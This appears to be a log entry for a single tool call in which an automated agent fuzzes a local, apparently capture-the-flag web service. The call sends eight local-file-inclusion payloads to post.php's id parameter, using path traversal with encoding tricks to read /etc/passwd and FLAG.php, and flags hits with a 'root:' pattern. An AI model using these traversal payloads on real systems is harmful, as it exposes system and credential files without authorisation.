# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":700,"max-requests":8,"regexp-match":"Post not found|root:|FLAG\\{|Script Kiddie","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["xx/../ScriptKiddie.php","../..//FLAG.php","../../FLAG.php","../..//etc/passwd","../../etc/passwd","..%2f..%2f%2fFLAG.php","../..//FLAG","..%252f..%252f%252fFLAG.php"]}},"identifier":"lfi_prefix_strip_discriminate"}
```

